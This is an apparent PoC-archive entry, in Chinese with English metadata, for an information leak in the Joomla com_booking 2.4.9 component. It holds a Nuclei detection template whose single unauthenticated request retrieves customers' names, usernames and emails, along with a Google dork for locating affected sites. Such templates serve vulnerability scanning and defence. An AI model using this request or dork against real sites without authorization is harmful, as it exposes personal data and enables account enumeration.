---
title: 'joomla-com-booking-component: Joomla! com_booking component 2.4.9 - Information Leak'
cve: ''
severity: 高危
type: ''
vendor: joomla
product: Joomla com booking component
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/joomla/joomla-com-booking-component.yaml
biupoc_url: https://poc.biu.life/ti/mnl5UJffXSKyWCen4KcKMDyuQlEFQAK6XiUeVHp_g-yWsKhbgSGFpGvBWGaT0qN48nlXbkSX8ZEEmaLrzZVuBg5UlMlfObZp0QVivIZspk6DVeWnxFyzcnU
references:
- https://www.exploit-db.com/exploits/51595
- https://privdayz.com/exploits/joomla-com_booking-component-2-4-9-information-leak-account-enumeration/
- https://docs.escape.tech/documentation/reference/vulnerabilities/joomla_com_booking_component/
- https://www.allsafe.com.tr/webapps-joomla-com_booking-component-2-4-9-information-leak-account-enumeration/
- https://allsafe.az/webapps-joomla-com_booking-component-2-4-9-information-leak-account-enumeration/
- https://cxsecurity.com/dorks/14
---

# joomla-com-booking-component: Joomla! com_booking component 2.4.9 - Information Leak

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mnl5UJffXSKyWCen4KcKMDyuQlEFQAK6XiUeVHp_g-yWsKhbgSGFpGvBWGaT0qN48nlXbkSX8ZEEmaLrzZVuBg5UlMlfObZp0QVivIZspk6DVeWnxFyzcnU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Joomla com booking component
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Joomla! com_booking component suffers from Information leak vulnerability in which sensitive or confidential data is unintentionally exposed or made accessible to unauthorized individuals or systems.

## PoC

```yaml
id: joomla-com-booking-component

info:
  name: Joomla! com_booking component 2.4.9 - Information Leak
  author: r3Y3r53
  severity: high
  description: |
    Joomla! com_booking component suffers from Information leak vulnerability in which sensitive or confidential data is unintentionally exposed or made accessible to unauthorized individuals or systems.
  reference:
    - https://www.exploit-db.com/exploits/51595
    - http://www.artio.net/downloads/joomla/book-it/book-it-2-free/download
  metadata:
    verified: true
    max-request: 1
    google-query: inurl:"index.php?option=com_booking"
  tags: joomla,info-leak,unauth,vuln

http:
  - raw:
      - |
        GET /index.php?option=com_booking&controller=customer&task=getUserData&id=123 HTTP/1.1

    host-redirects: true
    max-redirects: 2

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"name":'
          - '"username":'
          - '"email":'
        condition: and

      - type: regex
        part: body
        regex:
          - '^{.*}$'

      - type: word
        part: header
        words:
          - "text/html"

      - type: status
        status:
          - 200

    extractors:
      - type: json
        name: keys
        part: body
        json:
          - 'keys'
# digest: 4b0a00483046022100a6f211644a2c169f11ba2bbff5d821f1fcea290d4819970a7cb8305dfac3bbd7022100fa98eec3f53a87e9c89951ed489cad0c3d9d7ed9616c37fce08468b07ef53b41:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_joomla-com-booking-component-joomla-com-booking-component-2-4-9-information-leak.yaml`](../../pocs/2025/2025_joomla-com-booking-component-joomla-com-booking-component-2-4-9-information-leak.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/joomla/joomla-com-booking-component.yaml
- https://www.exploit-db.com/exploits/51595
- https://privdayz.com/exploits/joomla-com_booking-component-2-4-9-information-leak-account-enumeration/
- https://docs.escape.tech/documentation/reference/vulnerabilities/joomla_com_booking_component/
- https://www.allsafe.com.tr/webapps-joomla-com_booking-component-2-4-9-information-leak-account-enumeration/
- https://allsafe.az/webapps-joomla-com_booking-component-2-4-9-information-leak-account-enumeration/
- https://cxsecurity.com/dorks/14
